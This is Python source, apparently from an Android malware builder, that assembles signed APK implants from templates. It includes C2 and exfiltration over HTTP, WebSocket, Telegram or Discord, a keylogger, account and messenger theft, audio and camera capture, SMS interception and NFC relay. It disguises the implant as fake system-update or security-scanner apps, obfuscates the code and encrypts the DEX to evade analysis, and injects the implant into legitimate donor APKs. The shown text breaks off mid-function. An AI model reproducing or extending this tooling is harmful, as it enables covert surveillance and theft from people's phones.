import json, os, random, shutil, subprocess, secrets, hashlib, re
from pathlib import Path
from jinja2 import Environment, FileSystemLoader
from .java_obfuscation import (
    encrypt_java_source, generate_decryptor_class,
    generate_java_junk, insert_junk_into_java,
    convert_switch_to_ifelse,
    obfuscate_control_flow,
)

TEMPLATES_DIR = Path(__file__).parent.parent.parent / "templates" / "android"
NATIVE_TEMPLATES_DIR = TEMPLATES_DIR / "native"
COVERS_TEMPLATES_DIR = TEMPLATES_DIR / "covers"
from .constants import get_output_dir as _get_output_dir

SDK_ROOT   = Path(os.environ.get("ANDROID_HOME", str(Path.home() / "Android/Sdk")))


def _ver_key(path: Path) -> tuple:
    return tuple(int(x) for x in re.findall(r"\d+", path.name))


def _sdk_roots() -> list[Path]:
    roots = [Path(os.environ.get("ANDROID_HOME", "") or "/nonexistent"),
             Path(os.environ.get("ANDROID_SDK_ROOT", "") or "/nonexistent"),
             Path.home() / "Android/Sdk",
             Path("/opt/android-sdk")]
    seen, out = set(), []
    for r in roots:
        if r.is_dir() and r not in seen:
            seen.add(r)
            out.append(r)
    return out


# Build-tools must be the newest found in any SDK root. Old d8 releases crash on
# some valid class files (build-tools 34.0.0 / d8 8.2.2: NullPointerException),
# so always use the highest version available anywhere on the machine.
def _pick_build_tools() -> Path | None:
    best = None
    for root in _sdk_roots():
        bt = root / "build-tools"
        if not bt.is_dir():
            continue
        for d in bt.iterdir():
            if (d / "d8").exists() and (d / "aapt2").exists() and (d / "apksigner").exists():
                if best is None or _ver_key(d) > _ver_key(best):
                    best = d
    return best


def _pick_platform() -> Path | None:
    """Prefer android-34 (the manifest target). Otherwise the highest available."""
    cands = []
    for root in _sdk_roots():
        pf = root / "platforms"
        if not pf.is_dir():
            continue
        cands += [d for d in pf.iterdir() if (d / "android.jar").exists()]
    if not cands:
        return None
    for c in cands:
        if c.name == "android-34":
            return c
    return max(cands, key=_ver_key)


BUILD_TOOLS= _pick_build_tools()
PLATFORM   = _pick_platform()
AAPT2      = BUILD_TOOLS / "aapt2"   if BUILD_TOOLS else None
D8         = BUILD_TOOLS / "d8"       if BUILD_TOOLS else None
APKSIGNER  = BUILD_TOOLS / "apksigner" if BUILD_TOOLS else None
ANDROID_JAR= PLATFORM / "android.jar" if PLATFORM else None

def _find_ndk() -> Path:
    # 1. explicit env var
    e = os.environ.get("ANDROID_NDK_ROOT", "")
    if e and Path(e).exists():
        return Path(e)
    # 2. NDK in any SDK root (~/Android/Sdk, ANDROID_HOME, /opt/android-sdk, ...)
    best = None
    for root in _sdk_roots():
        ndk_dir = root / "ndk"
        if not ndk_dir.is_dir():
            continue
        for v in ndk_dir.iterdir():
            if v.is_dir() and (best is None or _ver_key(v) > _ver_key(best)):
                best = v
    if best is not None:
        return best
    # 5. standalone NDK in common system paths
    for pat in (
        "/opt/android-ndk-*",
        "/usr/local/android-ndk-*",
        "/usr/android-ndk-*",
        str(Path.home() / "android-ndk-*"),
    ):
        import glob as _glob
        candidates = sorted(_glob.glob(pat))
        if candidates:
            return Path(candidates[-1])
    return Path("")

NDK_ROOT  = _find_ndk()
NDK_BUILD = NDK_ROOT / "ndk-build" if NDK_ROOT.exists() else None

PKG_DEFAULT = "com.android.system.manager"

COVER_MAP = {
    "system_update":    "SystemUpdateActivity",
    "security_scanner": "SecurityScannerActivity",
    "battery_optimizer":"BatteryOptimizerActivity",
    "wifi_analyzer":    "WifiAnalyzerActivity",
    "file_manager":     "FileManagerActivity",
}

COVER_LABELS = {
    "system_update":    "System Update",
    "security_scanner": "Security Scanner",
    "battery_optimizer":"Battery Optimizer",
    "wifi_analyzer":    "WiFi Analyzer",
    "file_manager":     "File Manager",
}


def _transport_key_bytes(config: dict) -> str:
    """Return 32 XOR key bytes as Java byte-array literal elements."""
    key_hex = config.get("transport_key_hex")
    if not key_hex:
        key = secrets.token_bytes(32)
        config["transport_key_hex"] = key.hex()
    else:
        key = bytes.fromhex(key_hex)
    return ", ".join(f"(byte)0x{b:02x}" for b in key)


def build_android(config: dict, output_name: str) -> dict:
    if not ANDROID_JAR or not ANDROID_JAR.exists():
        return {"status": "error", "error": "Android SDK not found — check ANDROID_HOME"}

    if (config.get("android") or {}).get("trojan_bind", False):
        return _bind_trojan(config, output_name)

    pkg      = config.get("android", {}).get("package", PKG_DEFAULT)
    pkg_path = pkg.replace(".", "/")
    name_hash = hashlib.md5(output_name.encode()).hexdigest()[:8]
    build_dir = _get_output_dir() / f"{output_name}_{name_hash}_android"
    build_dir.mkdir(parents=True, exist_ok=True)

    src_dir = build_dir / "src" / pkg_path
    mod_dir = src_dir / "modules"
    res_dir = build_dir / "res"
    # Wipe stale generated sources so removed modules don't linger
    if src_dir.exists():
        shutil.rmtree(src_dir)
    src_dir.mkdir(parents=True, exist_ok=True)
    mod_dir.mkdir(parents=True, exist_ok=True)
    (res_dir / "values").mkdir(parents=True, exist_ok=True)
    (res_dir / "drawable").mkdir(parents=True, exist_ok=True)

    config["transport_key_c_bytes"] = _transport_key_bytes(config)
    config["android"] = config.get("android") or {}
    config["android"].setdefault("package", PKG_DEFAULT)

    kd = config.get("kill_date", "")
    if kd:
        try:
            from datetime import datetime
            config["kill_date_ms"] = int(datetime.fromisoformat(kd).timestamp() * 1000)
        except Exception:
            config["kill_date_ms"] = 0
    else:
        config["kill_date_ms"] = 0

    cap_names = [m["name"] for m in config.get("capabilities", [])]

    for cap in config.get("capabilities", []):
        if cap.get("name") == "telegram" and cap.get("standalone"):
            config["tg_bot_token"] = cap.get("bot_token", "")
            config["tg_chat_id"] = cap.get("chat_id", "0")
            config["tg_poll_interval"] = cap.get("poll_interval", 3)
        if cap.get("name") == "discord" and cap.get("standalone"):
            config["dc_bot_token"] = cap.get("bot_token", "")
            config["dc_guild_id"] = cap.get("guild_id", "0")
            config["dc_operator_role"] = cap.get("operator_role_id", "")
            config["dc_poll_interval"] = cap.get("poll_interval", 3)

    jenv = Environment(loader=FileSystemLoader(str(TEMPLATES_DIR)), keep_trailing_newline=True)
    jenv.globals["config"] = config

    def render(tmpl_name: str, dest: Path, mod=None):
        tmpl = jenv.get_template(tmpl_name)
        ctx  = {"config": config}
        if mod:
            ctx["mod"] = mod
        dest.write_text(tmpl.render(**ctx))

    use_ndk = (config.get("android") or {}).get("ndk", False)

    if use_ndk:
        _prepare_native_config(config)
    elif (config.get("android") or {}).get("dex_encrypt", False):
        _prepare_dex_key(config)

    # ── Core files ──
    transport = config.get("transport", "http")
    is_tg = any(c.get("name") == "telegram" and c.get("standalone") for c in config.get("capabilities", []))
    is_dc = any(c.get("name") == "discord" and c.get("standalone") for c in config.get("capabilities", []))
    if is_tg:
        exfil_tmpl = "ExfilTelegram.java.j2"
    elif is_dc:
        exfil_tmpl = "ExfilDiscord.java.j2"
    elif transport == "ws":
        exfil_tmpl = "ExfilWs.java.j2"
    elif transport == "http":
        exfil_tmpl = "ExfilHttp.java.j2"
    else:
        exfil_tmpl = "Exfil.java.j2"
    render("MainActivity.java.j2",  src_dir / "MainActivity.java")
    render("C2Service.java.j2",     src_dir / "C2Service.java")
    render("BootReceiver.java.j2",  src_dir / "BootReceiver.java")
    render(exfil_tmpl, src_dir / "Exfil.java")
    is_http = (transport in ("http", "ws")) and not is_tg and not is_dc
    if not use_ndk:
        render("ShellHttp.java.j2" if is_http else "Shell.java.j2", src_dir / "Shell.java")
    else:
        if is_http or is_tg or is_dc:
            render("ShellHttp.java.j2" if is_http else "Shell.java.j2", src_dir / "Shell.java")
    render("CmdDispatch.java.j2",   src_dir / "CmdDispatch.java")
    render("BatteryBypass.java.j2", src_dir / "BatteryBypass.java")
    render("modules/ScreenStreamModule.java.j2", mod_dir / "ScreenStreamModule.java")
    render("modules/ScreenRecorder.java.j2", mod_dir / "ScreenRecorder.java")
    render("ScreenCaptureActivity.java.j2", src_dir / "ScreenCaptureActivity.java")
    render("ScreenRecordActivity.java.j2", src_dir / "ScreenRecordActivity.java")
    render("modules/OverlayManager.java.j2", mod_dir / "OverlayManager.java")
    render("OverlayActivity.java.j2", src_dir / "OverlayActivity.java")
    render("modules/NotificationInterceptor.java.j2", mod_dir / "NotificationInterceptor.java")
    render("modules/KeyloggerModule.java.j2", mod_dir / "KeyloggerModule.java")
    render("modules/AppInventory.java.j2", mod_dir / "AppInventory.java")
    render("modules/PackageReceiver.java.j2", mod_dir / "PackageReceiver.java")
    render("modules/IconHider.java.j2", mod_dir / "IconHider.java")
    render("modules/MediaExfil.java.j2", mod_dir / "MediaExfil.java")
    render("modules/AccountStealer.java.j2", mod_dir / "AccountStealer.java")
    render("modules/AmbientAudio.java.j2", mod_dir / "AmbientAudio.java")
    render("modules/DormantMode.java.j2", mod_dir / "DormantMode.java")
    render("modules/MessengerScraper.java.j2", mod_dir / "MessengerScraper.java")
    render("modules/RuntimeModuleLoader.java.j2", mod_dir / "RuntimeModuleLoader.java")
    render("modules/CameraVideoModule.java.j2", mod_dir / "CameraVideoModule.java")
    render("modules/AppManager.java.j2", mod_dir / "AppManager.java")
    render("modules/DualSim.java.j2", mod_dir / "DualSim.java")
    render("DormantReceiver.java.j2", src_dir / "DormantReceiver.java")
    render("WatchdogService.java.j2", src_dir / "WatchdogService.java")
    render("WatchdogReceiver.java.j2", src_dir / "WatchdogReceiver.java")
    render("WatchdogJob.java.j2", src_dir / "WatchdogJob.java")
    render("ImplantAdminReceiver.java.j2", src_dir / "ImplantAdminReceiver.java")
    xml_dir = res_dir / "xml"
    xml_dir.mkdir(parents=True, exist_ok=True)
    shutil.copy2(str(TEMPLATES_DIR / "res" / "xml" / "device_admin.xml"),
                  str(xml_dir / "device_admin.xml"))
    if any(c.get("name") == "nfc_relay" for c in config.get("capabilities", [])):
        shutil.copy2(str(TEMPLATES_DIR / "res" / "xml" / "nfc_aid.xml"),
                     str(xml_dir / "nfc_aid.xml"))
    if any(c.get("name") == "nfc_relay" for c in config.get("capabilities", [])):
        render("NfcRelayService.java.j2", src_dir / "NfcRelayService.java")
        render("NfcBeacon.java.j2", src_dir / "NfcBeacon.java")
        render("AndroidManifest.xml.j2", build_dir / "AndroidManifest.xml")

    if use_ndk:
        render("NativeBridge.java.j2", src_dir / "NativeBridge.java")

    perm_strategy = (config.get("android") or {}).get("perm_strategy", "aggressive")
    if perm_strategy != "aggressive":
        render("PermissionScheduler.java.j2", src_dir / "PermissionScheduler.java")
        render("PermissionRequestActivity.java.j2", src_dir / "PermissionRequestActivity.java")

    a11y_enabled = (config.get("android") or {}).get("accessibility", False)
    render("modules/ImplantAccessibilityService.java.j2",
           mod_dir / "ImplantAccessibilityService.java")
    if a11y_enabled:
        render("A11yPromptActivity.java.j2", src_dir / "A11yPromptActivity.java")
        xml_dir = res_dir / "xml"
        xml_dir.mkdir(parents=True, exist_ok=True)
        shutil.copy2(str(TEMPLATES_DIR / "res" / "xml" / "accessibility_config.xml"),
                      str(xml_dir / "accessibility_config.xml"))

    anti_debug = (config.get("android") or {}).get("anti_debug", True)
    if anti_debug and not use_ndk:
        render("modules/AntiAnalysis.java.j2", mod_dir / "AntiAnalysis.java")

    # ── Module files ──
    MODULE_MAP = {
        "recon":       "ReconModule",
        "audio":       "AudioModule",
        "camera":      "CameraModule",
        "file_exfil":  "FileExfilModule",
        "sms":         "SmsModule",
        "location":    "LocationModule",
        "shell":       "ShellModule",
        "selfdestruct":"SelfdestructModule",
    }
    for cap in config.get("capabilities", []):
        name = cap["name"]
        if name in MODULE_MAP:
            tmpl_file = f"modules/{MODULE_MAP[name]}.java.j2"
            try:
                render(tmpl_file, mod_dir / f"{MODULE_MAP[name]}.java", mod=cap)
            except Exception:
                pass
        if name == "sms":
            render("modules/SmsReceiver.java.j2", mod_dir / "SmsReceiver.java", mod=cap)
        if name == "camera":
            render("modules/CameraActivity.java.j2", mod_dir / "CameraActivity.java", mod=cap)
        if name == "audio":
            render("modules/AudioActivity.java.j2", mod_dir / "AudioActivity.java", mod=cap)
            render("modules/CallRecordReceiver.java.j2", mod_dir / "CallRecordReceiver.java", mod=cap)

    if config["kill_date_ms"] and "selfdestruct" not in cap_names:
        render("modules/SelfdestructModule.java.j2", mod_dir / "SelfdestructModule.java")

    # ── Cover app template ──
    cover = (config.get("android") or {}).get("cover_template", "")
    if cover and cover in COVER_MAP:
        cover_env = Environment(loader=FileSystemLoader(str(COVERS_TEMPLATES_DIR)),
                                keep_trailing_newline=True)
        cover_tmpl = cover_env.get_template(f"{COVER_MAP[cover]}.java.j2")
        (src_dir / f"{COVER_MAP[cover]}.java").write_text(
            cover_tmpl.render(config=config))
        if not config["android"].get("app_label") or config["android"]["app_label"] == "System Manager":
            config["android"]["app_label"] = COVER_LABELS.get(cover, "System Manager")

    # ── Resources ──
    strings_xml = ('<?xml version="1.0" encoding="utf-8"?><resources>'
        f'<string name="app_name">{config["android"].get("app_label","System Manager")}</string>')
    if a11y_enabled:
        strings_xml += '<string name="a11y_desc">Enables enhanced device protection and security monitoring.</string>'
    if any(c.get("name") == "nfc_relay" for c in config.get("capabilities", [])):
        strings_xml += '<string name="nfc_relay_desc">Contactless card emulation</string>'
    strings_xml += '</resources>'
    (res_dir / "values" / "strings.xml").write_text(strings_xml)


    # minimal placeholder icon (1x1 white PNG)
    _write_placeholder_icon(res_dir / "drawable" / "ic_launcher.png")

    # ── Obfuscation ──
    obf = config.get("obfuscation") or {}

    if obf.get("string_encryption"):
        sc_key = secrets.token_bytes(32)
        sc_class = f"SC{secrets.token_hex(3)}"
        dec_src = generate_decryptor_class(pkg, sc_class, sc_key)
        (src_dir / f"{sc_class}.java").write_text(dec_src)

        sc_fqcn = f"{pkg}.{sc_class}"
        sc_id = 0
        for jf in sorted(src_dir.rglob("*.java")):
            if jf.name == f"{sc_class}.java":
                continue
            src = jf.read_text()
            if "CmdDispatch" in jf.name:
                src, sc_id = convert_switch_to_ifelse(src, sc_key, sc_class, sc_id)
            src, sc_id = encrypt_java_source(src, sc_key, sc_class, sc_id,
                                             import_fqcn=sc_fqcn)
            jf.write_text(src)

    if obf.get("junk_code"):
        junk = generate_java_junk(random.randint(4, 7))
        for jf in sorted(src_dir.rglob("*.java")):
            if obf.get("string_encryption") and jf.name.startswith("SC"):
                continue
            src = jf.read_text()
            if "public class " in src:
                src = insert_junk_into_java(src, junk)
                jf.write_text(src)
            junk = generate_java_junk(random.randint(4, 7))

    if obf.get("control_flow"):
        for jf in sorted(src_dir.rglob("*.java")):
            if obf.get("string_encryption") and jf.name.startswith("SC"):
                continue
            src = jf.read_text()
            if "public class " in src:
                src = obfuscate_control_flow(src)
                jf.write_text(src)

    if obf.get("resource_obf"):
        _obfuscate_resources(res_dir, config)

    # ── NDK native build ──
    if use_ndk:
        ndk_result = _build_native(config, build_dir)
        if ndk_result:
            return ndk_result

    # ── Compile ──
    class_dir = build_dir / "classes"
    if class_dir.exists():
        shutil.rmtree(class_dir)
    class_dir.mkdir(exist_ok=True)

    java_files = list((build_dir / "src").rglob("*.java"))
    if not java_files:
        return {"status": "error", "error": "No Java sources generated"}

    result = subprocess.run(
        ["javac", "-source", "8", "-target", "8",
         "-cp", str(ANDROID_JAR),
         "-d", str(class_dir),
         "-proc:none"] + [str(f) for f in java_files],
        capture_output=True, text=True)
    if result.returncode != 0:
        return {"status": "error", "error": result.stderr[:3000]}

    # ── Dex (D8 or R8) ──
    class_files = list(class_dir.rglob("*.class"))
    if obf.get("r8"):
        dex_result = _run_r8(class_files, build_dir, pkg)
    else:
        dex_result = subprocess.run(
            [str(D8), "--release", "--output", str(build_dir)] + [str(f) for f in class_files],
            capture_output=True, text=True)
    if dex_result.returncode != 0:
        return {"status": "error", "error": dex_result.stderr[:3000]}

    # ── DEX encryption (Phase 4) ──
    dex_encrypt = (config.get("android") or {}).get("dex_encrypt", False)
    if dex_encrypt:
        if use_ndk:
            dex_result = _encrypt_and_bootstrap(config, build_dir, jenv, src_dir, class_dir)
        else:
            dex_result = _encrypt_and_bootstrap_java(config, build_dir, jenv, src_dir, class_dir)
        if dex_result:
            return dex_result

    # ── Package resources with aapt2 ──
    compiled_res = build_dir / "compiled_res"
    if compiled_res.exists():
        shutil.rmtree(compiled_res)
    compiled_res.mkdir(exist_ok=True)

    subprocess.run([str(AAPT2), "compile", "--dir", str(res_dir),
                    "-o", str(compiled_res / "res.zip")], capture_output=True)

    unsigned_apk = build_dir / "unsigned.apk"
    link_cmd = [str(AAPT2), "link",
         "-o", str(unsigned_apk),
         "--manifest", str(build_dir / "AndroidManifest.xml"),
         "-I", str(ANDROID_JAR),
         "--auto-add-overlay",
         str(compiled_res / "res.zip")]
    assets_dir = build_dir / "assets"
    if assets_dir.exists() and any(assets_dir.iterdir()):
        link_cmd.extend(["-A", str(assets_dir)])
    link_result = subprocess.run(link_cmd, capture_output=True, text=True)
    if link_result.returncode != 0:
        return {"status": "error", "error": link_result.stderr[:3000]}

    # ── Add classes.dex + native libs ──
    import zipfile
    with zipfile.ZipFile(str(unsigned_apk), "a") as z:
        z.write(str(build_dir / "classes.dex"), "classes.dex")
        if use_ndk:
            native_libs = build_dir / "libs"
            if native_libs.exists():
                for so_file in native_libs.rglob("*.so"):
                    arc_path = "lib/" + str(so_file.relative_to(native_libs))
                    z.write(str(so_file), arc_path)

    # ── Sign ──
    keystore = _ensure_keystore(pkg)
    signed_apk = build_dir / f"{output_name}.apk"
    sign_result = subprocess.run(
        [str(APKSIGNER), "sign",
         "--ks", str(keystore),
         "--ks-pass", "pass:keypass1",
         "--ks-key-alias", "release",
         "--key-pass", "pass:keypass1",
         "--out", str(signed_apk),
         str(unsigned_apk)],
        capture_output=True, text=True)
    if sign_result.returncode != 0:
        return {"status": "error", "error": sign_result.stderr[:3000]}

    (build_dir / "build_config.json").write_text(json.dumps(config, indent=2,
        default=lambda o: o.hex() if isinstance(o, bytes) else str(o)))

    result = {"status": "success", "apk": str(signed_apk), "package": pkg,
              "build_id": build_dir.name, "binary_size": signed_apk.stat().st_size}

    staged_path = config.get("_staged_payload_path")
    if staged_path and Path(staged_path).exists():
        result["staged_payload"] = staged_path

    return result


def _prepare_native_config(config: dict):
    """Pre-compute XOR-encrypted strings for native templates."""
    str_xor_key = secrets.token_bytes(1)[0]
    if str_xor_key == 0:
        str_xor_key = 0x42
    config["_str_xor_key"] = str_xor_key

    def encrypt_str(s: str) -> str:
        return ", ".join(f"0x{(ord(c) ^ str_xor_key):02x}" for c in s)

    host = config.get("c2_host", "10.0.0.1")
    config["_enc_host"] = encrypt_str(host)
    config["_enc_host_len"] = len(host)

    config["_enc_username"] = encrypt_str("android")
    config["_enc_ostype"] = encrypt_str("android")

    key_hex = config.get("transport_key_hex", "00" * 32)
    key_bytes = bytes.fromhex(key_hex)
    config["_transport_key_c"] = ", ".join(f"0x{b:02x}" for b in key_bytes)
    config["_transport_key_len"] = len(key_bytes)

    if (config.get("android") or {}).get("dex_encrypt", False):
        dex_key = secrets.token_bytes(32)
        dex_iv = secrets.token_bytes(16)
        config["_dex_key"] = dex_key
        config["_dex_iv"] = dex_iv
        config["_dex_key_c"] = ", ".join(f"0x{b:02x}" for b in dex_key)
        config["_dex_iv_c"] = ", ".join(f"0x{b:02x}" for b in dex_iv)


def _build_native(config: dict, build_dir: Path) -> dict | None:
    """Render native templates and compile with NDK. Returns error dict or None on success."""
    if not NDK_BUILD or not NDK_BUILD.exists():
        return {"status": "error",
                "error": "Android NDK not found — set ANDROID_NDK_ROOT or install via sdkmanager"}

    jni_dir = build_dir / "jni"
    if jni_dir.exists():
        shutil.rmtree(jni_dir)
    jni_dir.mkdir(parents=True)

    nenv = Environment(loader=FileSystemLoader(str(NATIVE_TEMPLATES_DIR)),
                       keep_trailing_newline=True)
    nenv.globals["config"] = config

    for tmpl_name in ("implant.h.j2", "implant.c.j2", "transport.h.j2", "transport.c.j2",
                       "Android.mk.j2", "Application.mk.j2"):
        tmpl = nenv.get_template(tmpl_name)
        out_name = tmpl_name.replace(".j2", "")
        (jni_dir / out_name).write_text(tmpl.render(config=config))

    result = subprocess.run(
        [str(NDK_BUILD), f"NDK_PROJECT_PATH={build_dir}",
         f"NDK_OUT={build_dir / 'obj'}", f"NDK_LIBS_OUT={build_dir / 'libs'}",
         f"APP_BUILD_SCRIPT={jni_dir / 'Android.mk'}",
         f"NDK_APPLICATION_MK={jni_dir / 'Application.mk'}",
         "-j4"],
        capture_output=True, text=True, timeout=120)

    if result.returncode != 0:
        return {"status": "error",
                "error": f"NDK build failed:\n{result.stderr[:3000]}"}

    libs_dir = build_dir / "libs"
    so_count = len(list(libs_dir.rglob("*.so"))) if libs_dir.exists() else 0
    if so_count == 0:
        return {"status": "error", "error": "NDK build produced no .so files"}

    return None


def _encrypt_dex(dex_path: Path) -> tuple[bytes, bytes]:
    """AES-256-CBC encrypt a classes.dex file. Returns (ciphertext, 32-byte key + 16-byte iv)."""
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as crypto_padding

    plaintext = dex_path.read_bytes()
    key = secrets.token_bytes(32)
    iv = secrets.token_bytes(16)

    padder = crypto_padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()

    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    enc = cipher.encryptor()
    ct = enc.update(padded) + enc.finalize()

    return ct, key + iv


def _encrypt_and_bootstrap(config: dict, build_dir: Path,
                            jenv, src_dir: Path, class_dir: Path) -> dict | None:
    """Encrypt classes.dex and rebuild with bootstrap-only DEX."""
    dex_path = build_dir / "classes.dex"
    if not dex_path.exists():
        return {"status": "error", "error": "classes.dex not found for DEX encryption"}

    dex_key = config.get("_dex_key")
    dex_iv = config.get("_dex_iv")
    if not dex_key or not dex_iv:
        return {"status": "error", "error": "DEX encryption keys not generated"}

    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as crypto_padding

    plaintext = dex_path.read_bytes()
    padder = crypto_padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()
    cipher = Cipher(algorithms.AES(dex_key), modes.CBC(dex_iv))
    enc = cipher.encryptor()
    ct = enc.update(padded) + enc.finalize()

    assets_dir = build_dir / "assets"
    assets_dir.mkdir(exist_ok=True)
    (assets_dir / "a.dat").write_bytes(ct)

    # Build bootstrap-only DEX
    boot_src = build_dir / "boot_src"
    if boot_src.exists():
        shutil.rmtree(boot_src)
    pkg = (config.get("android") or {}).get("package", PKG_DEFAULT)
    pkg_path = pkg.replace(".", "/")
    boot_pkg_dir = boot_src / pkg_path
    boot_pkg_dir.mkdir(parents=True)

    tmpl = jenv.get_template("DexLoader.java.j2")
    (boot_pkg_dir / "DexLoader.java").write_text(tmpl.render(config=config))

    tmpl = jenv.get_template("NativeBridge.java.j2")
    (boot_pkg_dir / "NativeBridge.java").write_text(tmpl.render(config=config))

    boot_class = build_dir / "boot_classes"
    if boot_class.exists():
        shutil.rmtree(boot_class)
    boot_class.mkdir()

    boot_java = list(boot_src.rglob("*.java"))
    result = subprocess.run(
        ["javac", "-source", "8", "-target", "8",
         "-cp", str(ANDROID_JAR),
         "-d", str(boot_class),
         "-proc:none"] + [str(f) for f in boot_java],
        capture_output=True, text=True)
    if result.returncode != 0:
        return {"status": "error", "error": f"Bootstrap compile failed: {result.stderr[:2000]}"}

    boot_classes = list(boot_class.rglob("*.class"))
    dex_result = subprocess.run(
        [str(D8), "--release", "--output", str(build_dir)] + [str(f) for f in boot_classes],
        capture_output=True, text=True)
    if dex_result.returncode != 0:
        return {"status": "error", "error": f"Bootstrap dex failed: {dex_result.stderr[:2000]}"}

    return None


def _prepare_dex_key(config: dict):
    """Generate AES-256-CBC key material for pure-Java DEX encryption."""
    dex_key = secrets.token_bytes(32)
    dex_iv = secrets.token_bytes(16)
    config["_dex_key"] = dex_key
    config["_dex_iv"] = dex_iv
    key_material = dex_key + dex_iv
    config["_dex_key_java"] = ", ".join(f"(byte)0x{b:02x}" for b in key_material)


def _encrypt_and_bootstrap_java(config: dict, build_dir: Path,
                                 jenv, src_dir: Path, class_dir: Path) -> dict | None:
    """Encrypt classes.dex and rebuild with pure-Java DexDropper bootstrap."""
    dex_path = build_dir / "classes.dex"
    if not dex_path.exists():
        return {"status": "error", "error": "classes.dex not found for DEX encryption"}

    dex_key = config.get("_dex_key")
    dex_iv = config.get("_dex_iv")
    if not dex_key or not dex_iv:
        return {"status": "error", "error": "DEX encryption keys not generated"}

    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives import padding as crypto_padding

    plaintext = dex_path.read_bytes()
    padder = crypto_padding.PKCS7(128).padder()
    padded = padder.update(plaintext) + padder.finalize()
    cipher = Cipher(algorithms.AES(dex_key), modes.CBC(dex_iv))
    enc = cipher.encryptor()
    ct = enc.update(padded) + enc.finalize()

    dex_staged = (config.get("android") or {}).get("dex_staged", False)

    if dex_staged:
        stage_dir = build_dir / "stage_payload"
        stage_dir.mkdir(exist_ok=True)
        (stage_dir / "payload.bin").write_bytes(ct)
        config["_staged_payload_path"] = str(stage_dir / "payload.bin")
    else:
        assets_dir = build_dir / "assets"
        assets_dir.mkdir(exist_ok=True)
        (assets_dir / "a.dat").write_bytes(ct)

    boot_src = build_dir / "boot_src"
    if boot_src.exists():
        shutil.rmtree(boot_src)
    pkg = (config.get("android") or {}).get("package", PKG_DEFAULT)
    pkg_path = pkg.replace(".", "/")
    boot_pkg_dir = boot_src / pkg_path
    boot_pkg_dir.mkdir(parents=True)

    tmpl = jenv.get_template("DexDropper.java.j2")
    (boot_pkg_dir / "DexDropper.java").write_text(tmpl.render(config=config))

    boot_class = build_dir / "boot_classes"
    if boot_class.exists():
        shutil.rmtree(boot_class)
    boot_class.mkdir()

    boot_java = list(boot_src.rglob("*.java"))
    result = subprocess.run(
        ["javac", "-source", "8", "-target", "8",
         "-cp", str(ANDROID_JAR),
         "-d", str(boot_class),
         "-proc:none"] + [str(f) for f in boot_java],
        capture_output=True, text=True)
    if result.returncode != 0:
        return {"status": "error", "error": f"Bootstrap compile failed: {result.stderr[:2000]}"}

    boot_classes = list(boot_class.rglob("*.class"))
    dex_result = subprocess.run(
        [str(D8), "--release", "--output", str(build_dir)] + [str(f) for f in boot_classes],
        capture_output=True, text=True)
    if dex_result.returncode != 0:
        return {"status": "error", "error": f"Bootstrap dex failed: {dex_result.stderr[:2000]}"}

    return None


def _dex_to_temp_apk(dex_path: Path, build_dir: Path) -> Path:
    """Wrap a DEX file into a minimal APK so apktool can disassemble it."""
    import zipfile
    apk_path = build_dir / "implant_temp.apk"
    with zipfile.ZipFile(str(apk_path), "w") as z:
        z.write(str(dex_path), "classes.dex")
    return apk_path


def _bind_trojan(config: dict, output_name: str) -> dict:
    """Inject implant into an existing legitimate APK (trojan binding)."""
    from .constants import APK_DONOR_DIR

    apk_id = (config.get("android") or {}).get("trojan_apk_id", "")
    if not apk_id:
        return {"status": "error", "error": "No donor APK specified"}

    donor_apk = APK_DONOR_DIR / apk_id
    if not donor_apk.exists():
        return {"status": "error", "error": f"Donor APK not found: {apk_id}"}

    pkg = config.get("android", {}).get("package", PKG_DEFAULT)
    name_hash = hashlib.md5(output_name.encode()).hexdigest()[:8]
    build_dir = _get_output_dir() / f"{output_name}_{name_hash}_android"
    build_dir.mkdir(parents=True, exist_ok=True)

    implant_build = _build_implant_for_injection(config, build_dir)
    if implant_build.get("status") == "error":
        return implant_build

    implant_dex = implant_build["dex_file"]

    decompiled = build_dir / "decompiled"
    if decompiled.exists():
        shutil.rmtree(decompiled)

    result = subprocess.run(
        ["apktool", "d", str(donor_apk), "-o", str(decompiled), "-f"],
        capture_output=True, text=True, timeout=120)
    if result.returncode != 0:
        return {"status": "error", "error": f"apktool decode failed:\n{result.stderr[:2000]}"}

    existing_dex = sorted(decompiled.glob("smali*"))
    next_idx = len(existing_dex) + 1
    if next_idx <= 1:
        next_idx = 2
    next_smali = decompiled / f"smali_classes{next_idx}"
    next_smali.mkdir(parents=True, exist_ok=True)

    disasm_result = subprocess.run(
        ["apktool", "d", "--no-res", "-f",
         "-o", str(build_dir / "implant_disasm"),
         str(_dex_to_temp_apk(implant_dex, build_dir))],
        capture_output=True, text=True, timeout=60)
    if disasm_result.returncode != 0:
        return {"status": "error",
                "error": f"Implant disassembly failed:\n{disasm_result.stderr[:2000]}"}

    implant_smali = build_dir / "implant_disasm" / "smali"
    if implant_smali.exists():
        shutil.copytree(str(implant_smali), str(next_smali), dirs_exist_ok=True)

    use_ndk = (config.get("android") or {}).get("ndk", False)
    if use_ndk:
        native_libs = implant_build.get("libs_dir")
        if native_libs and native_libs.exists():
            lib_dest = decompiled / "lib"
            for so_file in native_libs.rglob("*.so"):
                abi = so_file.parent.name
                abi_dir = lib_dest / abi
                abi_dir.mkdir(parents=True, exist_ok=True)
                shutil.copy2(str(so_file), str(abi_dir / so_file.name))

    manifest_path = decompiled / "AndroidManifest.xml"
    if manifest_path.exists():
        _patch_donor_manifest(manifest_path, config)

    result = subprocess.run(
        ["apktool", "b", str(decompiled), "-o", str(build_dir / "repackaged.apk")],
        capture_output=True, text=True, timeout=120)
    if result.returncode != 0:
        return {"status": "error", "error": f"apktool build failed:\n{result.stderr[:2000]}"}

    keystore = _ensure_keystore(pkg)
    signed_apk = build_dir / f"{output_name}.apk"

    try:
        subprocess.run(
            ["zipalign", "-f", "4",
             str(build_dir / "repackaged.apk"),
             str(build_dir / "aligned.apk")],
            capture_output=True, text=True, timeout=30)
        to_sign = build_dir / "aligned.apk"
    except FileNotFoundError:
        to_sign = build_dir / "repackaged.apk"

    sign_result = subprocess.run(
        [str(APKSIGNER), "sign",
         "--ks", str(keystore),
         "--ks-pass", "pass:keypass1",
         "--ks-key-alias", "release",
         "--key-pass", "pass:keypass1",
         "--out", str(signed_apk),
         str(to_sign)],
